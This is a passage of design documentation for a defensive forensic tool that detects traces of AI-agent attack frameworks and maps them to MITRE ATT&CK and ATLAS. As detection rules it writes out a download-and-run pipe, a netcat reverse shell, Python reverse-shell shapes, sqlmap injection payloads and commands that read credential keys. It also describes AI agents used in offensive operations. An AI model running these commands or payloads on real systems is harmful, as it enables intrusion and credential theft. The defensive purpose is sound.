- `ReverseShell` reads the forms of Python too: a line that connects to a host and duplicates a
  descriptor with `dup2`, and an interactive shell, `"/bin/sh", "-i"`, given its input by
  `stdin=`. In a text that starts an interactive shell from a list of arguments, `["/bin/sh", "-i"]`
  or another shell with `-i`, a `connect` to a tuple and a `dup2` that puts the descriptor of an
  object onto 0, 1, 2 or `fd` count on lines of their own. A text that starts no interactive
  shell, as a daemon that sends its output to a log and connects a socket, shows neither. The host
  and the port of `connect` are subjects.
- A request of a web-server log is read as the line `Request.String` writes, section 10. Each
  pattern of a request is anchored on that line, its time in UTC or the `-` of a request that gives
  none, the client, the method and the status, and then reads the target, so no other text matches
  it. Each names the client that asked as the subject `asked by`. That label is an actor in the
  `labels` of `activities.json`: its subject did the act and was not acted on, so
  `activity.Evidence` holds it in `By`, apart from `Subjects`. It stands in the `ip` column of a
  finding and among the indicators, and in no target: not in `targets` and not in the Targeted
  section.
- `WordlistScan` is a spread of requests: one client answered 404 at thirty paths or more within
  ten minutes of the clock is a scan, and a client that misses a few paths is a visitor. The
  client is `to`, the path, without its query, `at`, and the time of the line cut after the tens
  of minutes, `2026-09-08T03:1` for 03:10 to 03:19, `in`. A slower scan is not shown, and neither
  is one whose thirty misses fall only across two windows. The requests with no time are in
  one window of their own. Behind a proxy that does not pass the client on, the misses of every
  visitor count as those of one client, section 10.
- `PathTraversalRequest` is a target whose path or parameter holds a traversal of two steps upward
  or more: `../` or `..\` as a whole step, at the start of the target or after `/`, `\`, `=`, `?`,
  `&`, `;`, `,`, `:` or white space, and `..%2F`, `..%5C` and `%2e%2e/`, which a request decoded
  once still holds, followed by a second step. One step, `?see=../`, is how a relative address is
  written, and shows nothing. Two dots in a name, `report..pdf`, are none. What the traversal leads
  to is the subject `file`.
- `SqlInjectionRequest` is a target that holds the shape of an injected query as sqlmap 1.10.12
  writes it (`sqlmapproject/sqlmap` at `0e3c137`). `UNION ALL SELECT` (`lib/core/agent.py:996`) or
  `UNION SELECT` (`data/xml/payloads/boolean_blind.xml:213`) counts where what follows `SELECT` is
  what a payload puts there: a `NULL` (`lib/core/option.py:2468`), a number, a function call, a
  bracket, as in `(SELECT ...)` (`lib/core/agent.py:999`, `:1046-1048`), or a quoted or hexadecimal
  literal; a word of prose, `union select query`, is none. `AND` or `OR` and a comparison of two
  numbers (`data/xml/payloads/boolean_blind.xml:167`, `:183`, `:199`) count where the keyword
  follows a value: a digit, a quote or a closing bracket (`data/xml/boundaries.xml:124-125`) stands
  before it, and the keyword is a whole word, so `where id and 1=1` is none. `SLEEP` and `PG_SLEEP`
  count after such an `AND`, `OR` or `RLIKE`, or after `SELECT` or `FROM`
  (`data/xml/payloads/time_blind.xml:56`, `:344`, `:505`;
  `data/xml/payloads/stacked_queries.xml:135`), so `wait for sleep(5)` is none. `BENCHMARK` and
  `WAITFOR DELAY` (`data/xml/payloads/time_blind.xml:180`, `:665`), and `EXTRACTVALUE` and
  `UPDATEXML` handed `CONCAT` (`data/xml/payloads/error_based.xml:97`, `:345`), count as they
  stand. A space between the words is white space, which `+` and `%20` read as, or `/**/`, which
  the tamper script `space2comment` writes (`tamper/space2comment.py:45`); around the `AND` or
  `OR` of a comparison it is one space or `/**/`. The word `select` alone
  is no injection.
- `CodeInjectionRequest` is a request whose target, written readable, holds the opening of an
  injection, a quotation mark, a comma, a whole number, a closing bracket and a line break, or
  a constructor after a line break, `; Shared Sub New` and `End Sub`: the requests `trace`
  reads the code of. The page the request has the server compile is the subject `file`. It is
  of Initial Access, `T1190`.
- `RefusedInjectionRequest` is a request of the error log of HTTP.sys whose target holds the
  opening of an injection as a client sends it, each character by its escape, `%E2%80%A8`,
  `%u2028` or `%0A` for the line break, and that HTTP.sys refused. It is marked `refused`, so it is read on
  those requests and on no other, and it is the one activity they show. It is of Initial
  Access, `T1190`, as an attempt: its impact says that the code started nothing.
- `MachineKeyRead` is a read of the machine keys of ASP.NET, which sign and decrypt a ViewState:
  `appcmd` handed `machineKey`; `findstr`, `find` or `Select-String` handed `machineKey`,
  `validationKey` or `decryptionKey`; `aspnet_regiis -pd` or `-pdf`; `reg query` of a key that
  holds `AutoGenKey`; and `MachineKeySection`, `ValidationKeyInternal`, `DecryptionKeyInternal`,
  `s_autogenKeys` or `GetSection("system.web/machineKey")` in code. Huntress, Sophos and eSentire
  report each command of this campaign (`docs/research/nemesiis/trace-back.md`, 2.4), and
  Arctic Wolf prints injected code that reads the field `s_autogenKeys`
  (`docs/research/nemesiis/injected-code.md`). A key of the
  registry is the subject `key`, a configuration file `file`. It is of Credential Access:
  `T1552.001` for a file and `T1552.002` for the registry.
- Nmap's service probe asks for `/nice%20ports%2C/Tri%6Eity.txt%2ebak`
  (`nmap-service-probes:14604`, Kali `7.99+dfsg-1kali1`), which a request decoded once holds as
  `/nice ports,/Trinity.txt.bak`: it is `ServiceProbe`, of Reconnaissance, `T1595` Active
  Scanning. ATT&CK files the probe of a public server from outside under Reconnaissance, and
  the Cairn research gives `T1595` for it (`docs/research/cairn/trace-back.md`, 2.2.1). The
  command `nmap` keeps its filing in `tactics.json`.
- A command a parameter carries is read as a script's command is, by the activities as they
  stand: `curl -s http://.../x.sh | sh` is `ShellDownloadAndExecute`, `cat /etc/passwd`
  `LocalAccountEnumeration`, and `nc <host> <port> -e /bin/sh` `ReverseShell`. A visitor's
  query whose words fit a pattern, a search for `port scan`, shows its activity too.
- A technique has two activities where a command and an output each show it:
  `LocalAccountEnumeration` is the command that lists the accounts, and `LocalAccountDiscovery`
  the output that holds them.

| Activity | Tactics | ATT&CK |
| --- | --- | --- |
| `GlobalAdministratorAssignment` | PrivilegeEscalation, Persistence | T1098.003 |
| `RoleAssignment` | PrivilegeEscalation, Persistence | T1098.003 |
| `AppRoleAssignment` | Persistence, PrivilegeEscalation | T1098.003 |
| `AppCredentialAddition` | Persistence | T1098.001 |
| `TokenRequest` | InitialAccess | T1078.004 |
| `GraphDirectoryEnumeration` | Discovery | T1087.004, T1069.003 |
| `MailboxAccess` | Collection | T1114.002 |
| `TeamsMessageAccess` | Collection | T1213.005 |
| `SharePointEnumeration` | Collection | T1213.002 |
| `KeyVaultSecretRead` | CredentialAccess | T1555.006 |
| `KeyVaultKeyUnwrap` | CredentialAccess | T1555.006 |
| `KeyVaultKeyEnumeration` | Discovery | T1580 |
| `AzureResourceEnumeration` | Discovery | T1580, T1526 |
| `FileDownload` | CommandAndControl | T1105 |
| `FileUpload` | Exfiltration | T1048 |
| `DownloadAndExecute` | Execution, CommandAndControl | T1059.001, T1105 |
| `ReflectiveCodeLoading` | Stealth | T1620 |
| `NativeApiCall` | Execution, Stealth | T1106, T1055 |
| `RuntimeCompilation` | Stealth | T1027.004 |
| `ProcessStart` | Execution | T1059, T1047 |
| `NetworkSocket` | CommandAndControl | T1095 |
| `SignedBinaryProxyExecution` | Stealth, Execution | T1218, T1127 |
| `RunKeyPersistence` | Persistence | T1547.001 |
| `ScheduledTaskCreation` | Persistence, Execution | T1053.005 |
| `ServiceCreation` | Persistence, PrivilegeEscalation | T1543.003 |
| `EventLogClearing` | DefenseImpairment | T1685.005 |
| `LsassDump` | CredentialAccess | T1003.001 |
| `RegistryHiveDump` | CredentialAccess | T1003.002 |
| `RegistryQuery` | Discovery | T1012 |
| `CertificateExport` | CredentialAccess | T1649 |
| `AmsiBypass` | DefenseImpairment | T1685 |
| `DirectorySearch` | Discovery | T1087.002 |
| `ScheduledJobCreation` | Persistence, Execution | T1053.003, T1053.002, T1053.006 |
| `SystemdUnitCreation` | Persistence, PrivilegeEscalation | T1543.002 |
| `AccountCreation` | Persistence | T1136.001 |
| `SshKeyPersistence` | Persistence | T1098.004 |
| `ShellProfilePersistence` | Persistence | T1546.004 |
| `SudoersModification` | PrivilegeEscalation | T1548.003 |
| `SetuidBit` | PrivilegeEscalation | T1548.001 |
| `ContainerEscape` | PrivilegeEscalation | T1611 |
| `KernelModuleLoad` | Persistence, PrivilegeEscalation | T1547.006 |
| `DynamicLinkerHijack` | Stealth, Execution | T1574.006 |
| `SetuidFileSearch` | Discovery | T1083 |
| `ShadowFileRead` | CredentialAccess | T1003.008 |
| `PrivateKeyRead` | CredentialAccess | T1552.004 |
| `CredentialFileRead` | CredentialAccess | T1552.001 |
| `MachineKeyRead` | CredentialAccess | T1552.001, T1552.002 |
| `ShellHistoryRead` | CredentialAccess | T1552.003 |
| `CloudMetadataAccess` | CredentialAccess | T1552.005 |
| `ProcessMemoryDump` | CredentialAccess | T1003.007 |
| `ClusterSecretRead` | CredentialAccess | T1552.007 |
| `LogDeletion` | DefenseImpairment | T1685.006 |
| `HistoryClearing` | Stealth | T1070.003 |
| `HistoryDisabling` | DefenseImpairment | T1690 |
| `SecurityToolDisabling` | DefenseImpairment | T1685, T1685.004 |
| `FirewallDisabling` | DefenseImpairment | T1686 |
| `Timestomp` | Stealth | T1070.006 |
| `ReverseShell` | Execution, CommandAndControl | T1059.004, T1095 |
| `ArchiveCreation` | Collection | T1560.001 |
| `ServiceDiscovery` | Discovery | T1007 |
| `ShellDownloadAndExecute` | Execution, CommandAndControl | T1059.004, T1105 |
| `NetworkShareDiscovery` | Discovery | T1135 |
| `NetworkShareConnection` | LateralMovement | T1021.002 |
| `NetworkShareCollection` | Collection | T1039 |
| `LateralToolTransfer` | LateralMovement | T1570 |
| `NetworkShareConnectionRemoval` | Stealth | T1070.005 |
| `ApplicationWindowDiscovery` | Discovery | T1010 |
| `NetworkConfigurationDiscovery` | Discovery | T1016 |
| `InternetConnectionDiscovery` | Discovery | T1016.001 |
| `WifiDiscovery` | Discovery | T1016.002 |
| `RemoteSystemDiscovery` | Discovery | T1018 |
| `LoggedOnUserDiscovery` | Discovery | T1033 |
| `NetworkSniffing` | Discovery | T1040 |
| `NetworkServiceDiscovery` | Discovery | T1046 |
| `NetworkConnectionDiscovery` | Discovery | T1049 |
| `ProcessDiscovery` | Discovery | T1057 |
| `GroupEnumeration` | Discovery | T1069 |
| `LocalGroupEnumeration` | Discovery | T1069.001 |
| `DomainGroupEnumeration` | Discovery | T1069.002 |
| `CloudGroupEnumeration` | Discovery | T1069.003 |
| `SystemInformationDiscovery` | Discovery | T1082 |
| `FileAndDirectoryDiscovery` | Discovery | T1083 |
| `AccountEnumeration` | Discovery | T1087 |
| `LocalAccountEnumeration` | Discovery | T1087.001 |
| `DomainAccountEnumeration` | Discovery | T1087.002 |
| `EmailAccountEnumeration` | Discovery | T1087.003 |
| `CloudAccountEnumeration` | Discovery | T1087.004 |
| `PeripheralDeviceDiscovery` | Discovery | T1120 |
| `SystemTimeDiscovery` | Discovery | T1124 |
| `PasswordPolicyDiscovery` | Discovery | T1201 |
| `BrowserInformationDiscovery` | Discovery | T1217 |
| `DomainTrustDiscovery` | Discovery | T1482 |
| `VirtualMachineCheck` | Discovery | T1497.001, T1497 |
| `UserActivityCheck` | Discovery | T1497.002 |
| `TimeBasedCheck` | Discovery | T1497.003 |
| `SoftwareDiscovery` | Discovery | T1518 |
| `SecuritySoftwareDiscovery` | Discovery | T1518.001 |
| `BackupSoftwareDiscovery` | Discovery | T1518.002 |
| `CloudServiceDiscovery` | Discovery | T1526 |
| `HostedServiceDiscovery` | Discovery | T1526 |
| `CloudServiceDashboard` | Discovery | T1538 |
| `CloudInfrastructureDiscovery` | Discovery | T1580 |
| `ContainerResourceDiscovery` | Discovery | T1613 |
| `SystemLocationDiscovery` | Discovery | T1614 |
| `SystemLanguageDiscovery` | Discovery | T1614.001 |
| `CloudStorageObjectDiscovery` | Discovery | T1619 |
| `DebuggerCheck` | Discovery | T1622 |
| `DeviceDriverDiscovery` | Discovery | T1652 |
| `LogEnumeration` | Discovery | T1654 |
| `VirtualMachineDiscovery` | Discovery | T1673 |
| `LocalStorageDiscovery` | Discovery | T1680 |
| `WebShellUpload` | Persistence | T1505.003 |
| `WebShellCommand` | Persistence, Execution | T1505.003, T1059 |
| `WebShellPolyglot` | Persistence, Stealth | T1505.003, T1036.008 |
| `PythonStartupHook` | Persistence, PrivilegeEscalation | T1546.018 |
| `EncodedScriptLoader` | Execution, Stealth | T1059.007, T1027.013 |
| `CronTableEntry` | Persistence, Execution | T1053.003 |
| `ServiceProbe` | Reconnaissance | T1595 |
| `WordlistScan` | Reconnaissance | T1595.003 |
| `PathTraversalRequest` | InitialAccess | T1190 |
| `SqlInjectionRequest` | InitialAccess | T1190 |
| `CodeInjectionRequest` | InitialAccess | T1190 |
| `RefusedInjectionRequest` | InitialAccess | T1190 |

## 12. Watchlist

`-intelfile` names a watchlist of known attacker infrastructure, and `intel` matches the
indicators of every file against it.

- The file is a JSON array of entries or a STIX 2.1 bundle. From a bundle, every quoted literal
  that an equality compares in the pattern of an `indicator` object is one entry, attributed to
  the name of the indicator, or to its id when it has no name.
- An entry that is an address range matches every address inside it.
- A match gives the finding its attribution and the severity `high`, and counts under
  `intel hits` in the summary.

## 13. Exposure and targets

`exposure.Extract` reads the text of every file and names what it holds that an attacker can use.
The rules are those of `exposures.json`, and the classes are described in the
[output schema](02-Output-Schema.md).

- A web-server log exposes nothing and names no target. What its requests hold is what a server was
  asked, not what an agent held or aimed at, so `command` reads no exposure from a file that
  `trace.IsWebLog` names, and its indicators feed neither the exposure nor the values of the
  `targeted` class. What an activity of a request acted on, the file a traversal leads to or the
  address a download fetches, is a subject of that activity, and is listed with the subjects of
  every other activity: in the `targets` of its finding and in the Targeted section. The client
  that asked is no subject, section 11. Its directive lines and the names of its fields are never
  read as `KEY value`, and an address a later script names is `prior` though a log holds it. No
  account or identifier of a log shows a technique.

- A text that is JSON is read by its fields: an object is one record, and a string that holds a
  command or a message is read as a line of its own. A text whose first line is a header that
  names a known field is read by its columns, each later line one record. Any other text is read
  line by line: every `KEY: value` and `KEY = value`, then the patterns. The sign between a name
  and its value is also `:=` and `=>`. A name of no kind may hold fields of its own, so its value
  is read for them: the arguments of `Client(api_key="...")`, and the parts of a connection
  string, `Server=db;User Id=sa;Pwd=...`.
- A field name is compared without case and punctuation. It is of a kind when it is one of the
  kind's keys or ends as one of its endings; the longest ending decides. `name` is a device only
  beside a field that says the row is a host.
- A pattern is tried only on a line that holds one of the texts it needs, and not on a line its
  `unless` matches. A line is searched to 8 KiB.
- A pattern names the service every value of it is of, or has a group named `host` for the host
  a value is for. `exposures.json` lists the services: the words of a field name that name each,
  the expressions its own values match, the hosts that issue its tokens, and whether the report
  gives it a group of its own. A public key of SSH is kept as its fingerprint.
- A value must match the kind's `valid` expression and must not match its `reject`: a
  placeholder, a boolean and a bare number are no password. A hash is exempt from `reject`,
  because a crypt hash begins as a placeholder does.
- `placeholder` is one expression for every kind of secret: what stands where a secret would is
  none. That is code that fetches one, `get_token()` and `os.getenv(`; a reference to one,
  `args.secret`, `var.db_password` and `m[8]`; the name of an option's value, `PASSWORD`; a
  word that says a value comes here, `your_api_key_here`; a type or a state, `string` and
  `expired`. `changeme` is a password that systems ship with, and is reported.
- A field that only ends as a secret does is excepted by its name: `boarding_pass`, and the
  tokens that page through results or guard a form, `nextToken` and `csrf_token`.
- A secret is found by the name of its field, by where it stands or by its shape. By name: a
  password, a passphrase, a secret, a token, and the keys an application is given, among them
  `AccountKey`, `ENCRYPTION_KEY`, `SIGNING_KEY` and `SECRET_KEY_BASE`. By where it stands: a
  flag such as `--client-secret`, a setting of `web.config`, a password of `unattend.xml`, a
  value of the registry, and a line of `.netrc`, `.pgpass` or `htpasswd`. By its shape: the
  key of a vendor, the secret of an application of Entra ID, the signature of a shared access
  address, and the address of a webhook.
- The `auth` of a Docker or npm configuration is Base64 of a name and a password, and is read
  as basic authentication is. A value that is not so is no secret.
- The email addresses, the IP addresses, the JSON web tokens, the AWS key identifiers and the
  private key headers come from the indicators of the trace. An address that follows `$` is a
  variable and a domain, and is left out.
- An address that signs a known tool, and a name that a protocol writes as an address, is no
  account: no value of any kind that is one is exposed or targeted, as section 17 sets out.
- The files are read in the order of the timeline. A value is `collected` when the first file
  that holds it is an output and `used` when it is a script.
- An account the scripts collected shows a technique of discovery, and its shape says which.
  `exposures.json` lists the shapes under `accounts`, and the first that fits is the account's:
  a name after its domain or a name of a directory is a domain account, an account of a
  service a cloud account, an address an email account, a line of the password file a local
  account, and the line that says who a command runs as or who is signed in the user of the
  system. An account of no shape shows that accounts were found, and no more.
- The output that holds a collected account first is the one that found it. Each of its lines
  that names the account shows what the shape says there, as an activity of that output with
  those lines: the tactic of the activity is the tactic ATT&CK files its technique under. An
  account a script brought shows nothing, nor does an output that holds an account again.
- A security identifier shows a technique as an account does, where an output holds it first:
  its authority and its relative identifier say what it is of. `exposures.json` lists the
  shapes under `identifiers`: a group of the machine, a group every domain has, the account of
  the ticket service, an account every machine and domain has, and an identifier a domain or
  a machine gave out, which is a group where its line calls it one and an account otherwise.
  A name beside its relative identifier, in a listing of a domain, is what the listing says.
- An identifier that a script holds first was brought, and shows nothing. One that says no
  more than that it was given out counts where nothing says more of it or of its line.
- A name on a line whose identifier is of a group is the name of the group: `Table.Extract`
  leaves it out of the usernames.
- A value that stands bare after a field name and a space, and is followed by the rest of a
  sentence, is not the value of the field: a script an agent writes is full of comments, and
  `Check user: verify the account exists` names no account. A secret is left out so only when
  it is one plain word.
- The secrets of a line are recorded when the whole line is read, so that each takes what the
  line says of it: the one account the line names, or its one application, and the one host
  the line names. A pattern marks an account that is named in passing, as in a path, so that it
  owns nothing, and a secret that is of no one, as the password of an exported key is.
- A JSON web token, bare or in base64, says whose it is and what it is for by its claims;
  `exposures.json` names the claims. `Table.Decoded` writes a token as its claims, base64 that
  holds text as the text, a document as its members and a key block as its type and
  fingerprint; a value whose bytes are not text is left as it stands.
- Whose a credential is said to be is an account of its own, so a username that only a token
  or a command names is listed.
- A secret seen without an account is the same secret seen with one, so the two are one row; a
  secret of one account that is used against several hosts is one row that names them.
- A line number is a line of the file. An indicator or an activity found in a decoded report or
  in a decoded payload has none.

The same pass gathers the targets: what the scripts name outright.

- An email address, a device or an address read from a script is a target; so is a domain,
  which is of no kind in an output. A name that is one folder of a Windows path, after a single
  backslash, is not a domain; after two it is the host of a share. `exposures.json` says which
  kinds are listed and under what title.
- A host of a vendor is no target: `exposures.json` lists the hosts any script reaches for,
  and `Table.Vendor` says whether a host is one of them.
- A target is `discovered` when a file that is not a script and stands earlier in the timeline
  holds the same value, and `prior` otherwise.
- Its script lines are quoted as they stand.

## 14. Intents

ARTEX runs each intent of its plan in a folder of its own, `tasks/<task>/i<number>`, with the
output of its commands in `cmd-output` below it, and names the worker's session
`exp<number>-worker-i<number>`. A file may carry the name of its intent in its own name as well.
Cairn runs on the operator's own infrastructure, so nothing it keeps of an intent stands on a
victim. What an investigator meets of a Cairn intent is a name a worker made there: Wiz reports
that the worker reuses the intent identifier in callbacks, DTD files, web shells and test
accounts (25 November 2026), and prints no example of one. The rules `file name` and `folder`
read such a name from a path, as they read one of ARTEX; `run folder` and `session` are ARTEX's
alone.
`intent.Table.Of` reads the intent from a path by the rules of `paths.json`.

- The rules are tried in order: the name of the file, then the run folder under `tasks`, then the
  session name, then any folder named `i` and a number. Within a rule the last match decides,
  the folder nearest the file; a file name is matched once, by the first name of an intent in
  it. The task is the one of the run folder of that intent, whichever rule named the intent.
- The last three folders of the path to the input folder count as part of each path, so a run
  folder that is read itself still names its intent and its task.
- `command` groups the steps of the timeline by intent. The period of an intent runs from the
  first of its files to be made until the last, by `evidence.File.Made`.
- The requests of the web-server logs that use the files of an intent are counted with it, with
  the times of the first and the last, as section 10 ties them: `asked`, `asked_from` and
  `asked_to` of `intents.csv`, and the line `asked for` of its block in the timeline. They leave
  its period as its files give it, and a web-server log among those files gives the period no
  time.
- The techniques of an intent are those of the activities its files show and of the commands
  they run: the ATT&CK techniques of `activities.json` and of `tactics.json`, and the ATLAS
  techniques section 16 gives them.
- The intents are ordered by when they began; one without a time comes last.
- `intent.Table.Classify` names the frameworks whose form an identifier has, by the `forms` of
  `paths.json`, in their order, and a rejected name has none. ARTEX numbers an intent by a
  `BIGSERIAL` row and writes the number as it is, so `i7` and `i4028`, never `i0007`. Cairn counts
  the intents of each project from 1 and pads the count to three digits, so `i001` and `i014`, and
  `i1000` past 999 (`cairn/src/cairn/server/services.py:36,43-44` of `oritera/Cairn` at
  `8e7e0ea`). `i014` has the form of Cairn alone, `i42` of ARTEX alone and `i292` of both.
- The form tells the two apart where it differs and attributes nothing: Wiz calls the pacing of
  intent identifiers a corroborating signal, not standalone attribution, and advises against
  alerting on an `i<N>` pattern alone. The timeline writes the form beside the intent, and
  `intents.csv` in its `form` column.

## 15. Assessment

The report ends with what the findings mean and what to do about them. Impacts and remediation
come from data files, and `assess` holds no knowledge of its own. Mitigation comes from the
catalogue of section 16.

- An impact or an action applies when one of its triggers is in the evidence: an activity, the
  tactic of a tool that ran, a watchlist match, or an exposed value of a kind it names. The
  tactics an activity adds do not trigger anything: the activity is named directly, so a
  reflective load is not read as log clearing.
- The basis and the files of each row say why it is there, so a reader can check the claim.
- An exposed value triggers an entry by its kind. A secret counts whether it was collected or
  used; a username, an email address, a device and an address count only when collected,
  because what the attacker brought is not what the environment lost.
- Each row lists the exposed accounts and credentials it concerns: every one of the kinds it
  names that counts, the credentials held in the files that show its activities and the tools
  of its tactics, and the accounts named on the lines that show them. A file that holds a
  credential is its script or its output, so a credential is taken by the file; an account is
  taken by the line, because a log names many accounts that an entry does not concern. A
  mitigation lists them by the activities it answers.
- The saved report keeps, for each row, what its activities act on and the lines that show it:
  the subjects and the lines of its activities and the first commands of each tool behind its
  tactics. A line an activity quotes is not quoted again for the tool that ran on it. The
  readout shows neither: a command is quoted once, with its finding.
- An impact lists up to five affected values of the indicator types it names, taken from the
  files that show it; an address is cut to its host.
- A test fails when an activity has no impact or no remediation, so a finding cannot be reported
  and then left out of the assessment.
- One impact is not found but assumed: the scripts were written by an AI agent, which is the
  premise of the tool. It applies whenever anything is found and stands for an ATLAS technique.
- A watchlist match is `high`.

## 16. MITRE ATT&CK and MITRE ATLAS

`internal/mitre/catalogue.json` is written by `scripts/mitre.py` from the ATT&CK enterprise bundle
of `mitre-attack/attack-stix-data` and a v6 file of `mitre-atlas/atlas-data`. It holds ATT&CK 20.1
and ATLAS 2026.10. The licences of both stand beside it, and it carries identifiers, names and a
one-sentence summary of each mitigation, not the full text of either framework.

- A tactic of `tactics.json` names its ATT&CK tactic and its ATLAS tactic. ATT&CK 20 has no
  Defense Evasion: it has Stealth and Defense Impairment, and so does this table. ATLAS keeps
  Defense Evasion, and both map to it.
- A technique is what is identified, and a tactic and an ATLAS technique follow from it. An
  activity of `activities.json` names its ATT&CK techniques and, of the tactics ATT&CK files
  them under, those it is of: a scheduled task is of Execution and of Persistence, and not of
  Privilege Escalation. `command` rejects an activity with a technique that ATT&CK files under
  none of its tactics, or with a tactic that ATT&CK files none of its techniques under.
- An ATT&CK technique infers its ATLAS techniques: those whose ATT&CK reference in ATLAS is the
  technique or the technique it is a part of, and those `analogues.json` gives the technique or
  the technique it is a part of. An activity names no ATLAS technique: its ATLAS techniques
  are those of its ATT&CK techniques.
- A command of `tactics.json` is filed under the ATT&CK technique it is by its name, and its
  tactic is the tactic that holds the technique: a tactic is its techniques, and `command`
  rejects a technique that ATT&CK does not file under that tactic. A command of several
  techniques is filed under each, in one tactic or in several, and shows them all. A command
  shows a technique as an activity does: in the block and the row of its intent, in the
  impact of its tactic and in the mitigations.
- An account that an output holds first shows a technique by its shape, as section 13 sets
  out: what the scripts collected says what they were looking for.
- Reconnaissance is `TA0043` of ATT&CK and `AML.TA0002` of ATLAS, of low severity. Its commands
  are the scanners of the web that section 11 names.
- A command whose technique is not named stands under `commands`. It gives its tactic alone,
  and the timeline lists it as a tool. A command is filed where its name alone says which
  technique it is, and ATT&CK files that technique under the tactic the table gives it.
- The mitigation rows of the report are not written here. For the techniques found, the
  catalogue gives the mitigations each framework links to them; a row is one mitigation, the
  techniques found that it addresses, and the activities and files that showed them. A
  technique that a command shows has its files and no activity.

## 17. Known tools

`internal/tooling/tools.json` lists the known attack tooling and grey tooling by the addresses
that sign their files and by the user agents they send. A tool is attack tooling when it is made to attack: to take credentials, to
poison or relay traffic, to find the paths of an attack in a directory, to move. It is grey
tooling when it is made for administrators and users and attackers use it too: a scanner of
networks, a client of a directory, a downloader. ATT&CK files both as software, and a tool carries
its identifier there where ATT&CK lists it.

- An address signs a tool when the binaries and sources of the tool carry it as their maker's:
  the address of an author, a maintainer or the project, in a banner, a help text, an author
  line, a copyright or the metadata of a package. An address a tool carries as data signs
  nothing: an example, a placeholder, the build of another system, the contact of a registry.
- What slopmop reads is what an attacker left on the hosts it reached. A tool comes there as a
  binary that was dropped, renamed or not, as a script that is the tool, such as
  `Invoke-Mimikatz.ps1`, or as what the tool printed into a file. Each holds the addresses that
  sign the tool.
- An address that signs a tool names no account of anyone the attacker reached. It is no
  indicator, no exposure and no target, and shows no discovery of an email account. The line it
  stands on names the maker, so what else that line names, a blog or a site, is no indicator
  either, where the line is no longer than the 200 bytes a signature keeps.
- A file that holds such an address is of the tool. An address two tools share names the one that
  carries more of the addresses the file holds, then the one the text of the file names, such as
  `mimikatz` or `kekeo`, and both where neither tells them apart. A binary has no text, so a
  binary that holds one address two tools share is of both.
- An output a tool printed records that the tool ran. The command `tools.json` gives the tool
  joins those of the file, with the line that holds the address as what shows it, and the
  tactics `tactics.json` files the command under follow. A script that is the tool and a binary
  record no run.
- A finding of the kind `tool` lists the files of a known tool and the first 24 lines that hold its
  addresses; a binary stands as the addresses it holds. A tool made to attack is `medium` at
  least, and a tool is as severe as the tactics of its command. `files.csv` names the known tools
  of each file, and the summary counts them.
- A tool that speaks HTTP names itself in the user agent it sends by default. `agents` gives
  texts in lower case, each of which such a user agent holds, as the tool's own source writes
  it; `OfAgent` names the tools whose text a user agent holds, whatever its case. A tool is named
  by its addresses, by its agents or by both, and one of the two is enough.
- A request of a web-server log whose user agent holds one records that the tool ran against
  the server. The user agent is read apart from the line of the request, and the line a tool is
  shown by is the same line as any other. The tool is a finding of the kind `tool` with those
  requests as its lines, its command joins the tools of the log, and the tactics of the command
  follow, as they do for an output a tool printed, whatever the role of the file of the log.
- A client that ordinary programs use too names no tool: curl, Wget, the libraries of Python
  and Go and a headless Chromium send a user agent of their own and show nothing by themselves.
  Neither does a tool whose default user agent is the string of a browser: nuclei, katana,
  dalfox, dirsearch, nikto and dirb.
- SSH writes the name of an algorithm, a method or an extension that IANA does not register as
  `name@domain` (RFC 4251, section 6). `tools.json` lists under `protocols` the names of that form
  that OpenSSH uses; such a name is no address, and neither it nor its domain is an indicator.

The addresses were read from the files of each tool as data; nothing was run.

| Tools | Read from |
| --- | --- |
| Impacket 0.13.1, NetExec 1.5.1, BloodHound.py 1.9.0, ldapdomaindump 0.9.4, lsassy 3.1.11, pypykatz 0.6.13, msldap 0.5.10, aiosmb 0.4.4, minikerberos 0.4.4, pywerview 0.3.3, Nmap 7.991 | their files and package metadata as Kali Linux 2026.4 installs them |
| Wget 1.25.0, OpenLDAP 2.6.14, OpenSSH 10.6p1 | the binaries of Kali Linux 2026.4 |
| mimikatz, kekeo, `Invoke-Mimikatz.ps1` of PowerSploit, Responder, SMBMap, theHarvester, Medusa, enum4linux, Hydra, CrackMapExec, NetExec, mitm6, ROADtools, Coercer, Evil-WinRM, iodine, lsassy, pypykatz | the source each project publishes |
| AdFind, PingCastle | the banner each prints |

Each tool below is one the Cairn worker image installs through `kali-linux-headless`
(`kali-meta` `debian/control` at `kali/2026.3.4`), apart from Claude Code, which the image pins.
Its text was read as data in its source: in Kali's packaging where that holds the tool, and
otherwise at the upstream tag the table names; nothing was run.

| Tool | Text | Read in |
| --- | --- | --- |
| Nmap | `nmap scripting engine` | `nselib/http.lua:160` of Kali's `nmap` at `kali/7.99+dfsg-1kali1` (`30865ea`) |
| ffuf | `fuzz faster u fool` | `pkg/runner/simple.go:130` of Kali's `ffuf` at `kali/2.1.0-0kali1` (`6571367`) |
| sqlmap | `sqlmap/` | `lib/core/settings.py:25-28` of `sqlmapproject/sqlmap` at `1.10.12` (`0e3c137`) |
| Hydra | `(hydra` | `hydra-http.c:110` and `hydra-http-form.c:1685` of `vanhauser-thc/thc-hydra` at `v9.9` (`bcd14dc`) |
| gobuster | `gobuster/` | `libgobuster/helpers.go:92` of Kali's `gobuster` at `kali/3.6.0-0kali1` (`a385f2e`) |
| wfuzz | `wfuzz/` | `src/wfuzz/facade.py:43` of `xmendez/wfuzz` at `v3.1.0` (`02a809d`) |
| WhatWeb | `whatweb/` | `lib/whatweb.rb:68` of `urbanadventurer/WhatWeb` at `v0.6.4` (`d279d93`) |
| WPScan | `wpscan v` | `lib/wpscan/browser.rb:32` of Kali's `wpscan` at `kali/4.1.0-0kali1` (`6103a0b`) |
| Claude Code | `claude-user (claude-code/` | `cli.js:491` of the published `@anthropic-ai/claude-code` `2.1.98`, which the Cairn image pins; no source repository is published |

Claude Code is grey tooling with no command: its page fetch sends that user agent for every
user of Claude Code, so it names the backend of a worker and no framework.

## 18. Fixtures

`internal/evidencetest/testdata/bash` and `powershell` are the evidence folders of the
AgentScriptTrace golden test in the VelociSacci repository (`tests/golden/fixtures/`), copied byte
for byte. They hold CRLF, UTF-16, byte-order-mark and binary files on purpose.

`entra`, `lolbin`, `linux`, `tooling`, `weblog` and `nemesiis` belong to this repository. `entra` is an agent's run against Entra ID,
Microsoft Graph and Azure Key Vault in bash, PowerShell and Python, with a JSON Lines log; it shows
the cloud activities of `activities.json` except the plain role assignment. `lolbin` is a run on a
Windows host with living-off-the-land binaries and .NET: six PowerShell scripts, a batch file, C#
source, an MSBuild project and a process-creation log, on documentation addresses. `linux` is a
run on a Linux host: six shell scripts and a Python script that survey it, read credentials, raise
privilege, keep access, reduce the record and stage data, with their outputs and an audit log in
